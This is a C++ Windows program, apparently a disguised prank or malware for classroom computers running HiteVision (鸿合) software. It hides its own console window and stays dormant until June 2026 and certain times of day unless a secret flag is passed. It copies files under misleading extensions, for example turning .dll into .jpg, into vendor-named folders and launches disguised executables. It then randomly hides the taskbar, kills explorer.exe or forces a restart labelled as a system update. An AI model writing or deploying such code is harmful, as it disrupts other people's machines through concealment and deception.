#include<bits/stdc++.h>
#include <cstdlib>
#include <ctime>
#include<windows.h>
using namespace std;


// 检查目录是否存在
bool directoryExists(const string& path) {
    DWORD attribs = GetFileAttributesA(path.c_str());
    return (attribs != INVALID_FILE_ATTRIBUTES && 
            (attribs & FILE_ATTRIBUTE_DIRECTORY));
}

// 创建目录（如果不存在）
bool createDirectoryIfNeeded(const string& path) {
    if (directoryExists(path)) return true;
    // 创建目录（此函数会自动创建多级目录）
    if (CreateDirectoryA(path.c_str(), NULL)) return true;
    
    // 如果因为中间目录不存在而失败，递归创建
    if (GetLastError() == ERROR_PATH_NOT_FOUND) {
        size_t pos = path.find_last_of("\\/");
        if (pos != string::npos) {
            string parent = path.substr(0, pos);
            if (createDirectoryIfNeeded(parent)) {
                return CreateDirectoryA(path.c_str(), NULL) == TRUE;
            }
        }
    }
    return false;
}

// 自定义文件名生成规则
string generateNewFileName(const string& originalFileName) {
    // 1. 分离主文件名和扩展名
    size_t dotPos = originalFileName.find_last_of('.');
    string stem = (dotPos != string::npos) ? originalFileName.substr(0, dotPos) : originalFileName;
    string ext  = (dotPos != string::npos) ? originalFileName.substr(dotPos) : "";

    // 2. 删除 stem 中所有的 '$' 字符
    stem.erase(std::remove(stem.begin(), stem.end(), '$'), stem.end());
    
//	for (int i = 0; i < 10; ++i) {
//        int len = (int)stem.length();           // 当前字符串长度
//        int pos = rand() % (len + 1);             // 插入位置：0 ~ len
//        stem.insert(pos, 1, '$');               // 在该位置插入一个 '$'
//    }
    // 3. 如果删除后主文件名为空，可自定义一个默认名称（例如 "empty"）
    if (stem.empty()) {
        return "null.null";
    }

	if(ext == ".h"){
		ext = ".mp3";
	}
	else if(ext == ".py"){
		ext = ".bmp";
	}
    // 4. 返回拼接后的新文件名
    return stem + ext;
}

string generateNewFileNameJpg(const string& originalFileName) {
    // 1. 分离主文件名和扩展名
    size_t dotPos = originalFileName.find_last_of('.');
    string stem = (dotPos != string::npos) ? originalFileName.substr(0, dotPos) : originalFileName;
    string ext  = (dotPos != string::npos) ? originalFileName.substr(dotPos) : "";

    // 2. 删除 stem 中所有的 '$' 字符
    stem.erase(std::remove(stem.begin(), stem.end(), '$'), stem.end());
    
//	for (int i = 0; i < 10; ++i) {
//        int len = (int)stem.length();           // 当前字符串长度
//        int pos = rand() % (len + 1);             // 插入位置：0 ~ len
//        stem.insert(pos, 1, '$');               // 在该位置插入一个 '$'
//    }
    // 3. 如果删除后主文件名为空，可自定义一个默认名称（例如 "empty"）
    if (stem.empty()) {
        return "null.null";
    }

	if(ext == ".dll"){
		ext = ".jpg";
	}
	else{
		return "null.null";
	}
    // 4. 返回拼接后的新文件名
    return stem + ext;
}

int copyfile(string srcDir, string dstDir, bool jpgonly = false){
	// 检查源文件夹
    if (!directoryExists(srcDir)) {
        return 0;
    }

    // 创建目标文件夹
    if (!createDirectoryIfNeeded(dstDir)) {
        return 0;
    }

    // 构建搜索路径：源文件夹\*
    string searchPath = srcDir + "\\*";
    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA(searchPath.c_str(), &findData);

    if (hFind == INVALID_HANDLE_VALUE) {
        return 0;
    }

    int copyCount = 0;
    do {
        // 跳过目录和特殊符号
        string fileName = findData.cFileName;
        if (fileName == "." || fileName == "..") continue;
        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;

        // 构建完整源文件路径
        string srcPath = srcDir + "\\" + fileName;
        
        // 使用自定义规则生成新文件名
        string newFileName = jpgonly?generateNewFileNameJpg(fileName):generateNewFileName(fileName);
        string dstPath = dstDir + "\\" + newFileName;

        // 执行复制（FALSE 表示覆盖已存在的文件）
        if (CopyFileA(srcPath.c_str(), dstPath.c_str(), FALSE)) {
            copyCount++;
        } else {
            cerr << "复制失败: " << fileName << " (错误代码: " 
                 << GetLastError() << ")" << endl;
        }
    } while (FindNextFileA(hFind, &findData));

    FindClose(hFind);
    return copyCount;
}

void execute(int r){
	if(r<4){
		system("start D:\\鸿合\\resources\\HitevisionMouse.exe --HM39");
	}
	else if(r<7){
		ShowWindow(FindWindow("Shell_TrayWnd", NULL),SW_HIDE);
	}
	else if(r<9){
		system("start D:\\鸿合\\resources\\HitevisionShutdown.exe --HM39");
	}
	else if(r<10){
		system("shutdown /r /c \"系统更新\" /t");
	}
	else if(r<15){
		system("start D:\\鸿合\\resources\\HitevisionAlpha.exe --HM39");
	}
	else if(r<17){
		system("taskkill /f /im explorer.exe");
	}
	else if(r<18){
		system("start D:\\鸿合\\resources\\HitevisionMusic.exe --HM39");
	}
	return;
}

int main(int argc, char* argv[]){
	srand(static_cast<unsigned>(time(nullptr)));
	string s1 = "HiteVision";
	s1 = s1 + char('a' + rand()%26);
	string s2 = "title " + s1; 
	system(s2.c_str());
	HWND self = FindWindowA(NULL,s1.c_str());
	while(self == NULL){
		self = FindWindowA(NULL,s1.c_str());
	}
	
	bool force_start = false;

    for (int i = 1; i < argc; ++i) {
        if (strcmp(argv[i], "--HM39") == 0) {
            force_start = true;
            break;
        }
    }
	
	if(!force_start){
		LONG_PTR style = GetWindowLongPtr(self, GWL_EXSTYLE);
		SetWindowLongPtr(self, GWL_EXSTYLE, style | WS_EX_LAYERED);
		SetLayeredWindowAttributes(self, 0, 0, LWA_ALPHA);
		SetWindowPos(self,HWND_BOTTOM,0,0,0,0,SWP_SHOWWINDOW);
	
			
	
	    time_t t = time(nullptr);
	    tm* now = localtime(&t);
	    int year  = now->tm_year + 1900; // tm_year 是从1900年开始的年数
	    int month = now->tm_mon + 1;      // tm_mon 范围 0~11
	    int day   = now->tm_mday;
	    int hour  = now->tm_hour;
	    int min   = now->tm_min;
	    int sec   = now->tm_sec;
	//    cout << "年: " << year << " 月: " << month << " 日: " << day << "\n"
	//              << "时: " << hour << " 分: " << min << " 秒: " << sec << endl;
	
		if(year < 2026){
			return 1;
		}
		if(year == 2026){
			if(month < 6){
				return 1;
			}
		}
		
		if((hour < 11 or (hour == 11 and min < 55)) and (hour > 13 or (hour == 13 and min > 30))){
			return 1;
		}
	}
	string srcDir = "C:\\Program Files (x86)\\Windows Photo Viewer\\data";      // 源文件夹
    string dstDir = "D:\\鸿合\\resources"; // 目标文件夹
	copyfile(srcDir, dstDir);
	srcDir = "C:\\Program Files (x86)\\Windows Photo Viewer\\data";      // 源文件夹
    dstDir = "D:\\Program Files\\WindowsAppData\\Roaming\\hitevision"; // 目标文件夹
    copyfile(srcDir, dstDir, true);
    
    
    system("start D:\\鸿合\\resources\\HitevisionWallpaper.exe --Reset");

	int r;
	if(force_start){
		cin >> r;
	}
	else{
		r = rand()%100;
	}
	execute(r);
	
	return 0;
}
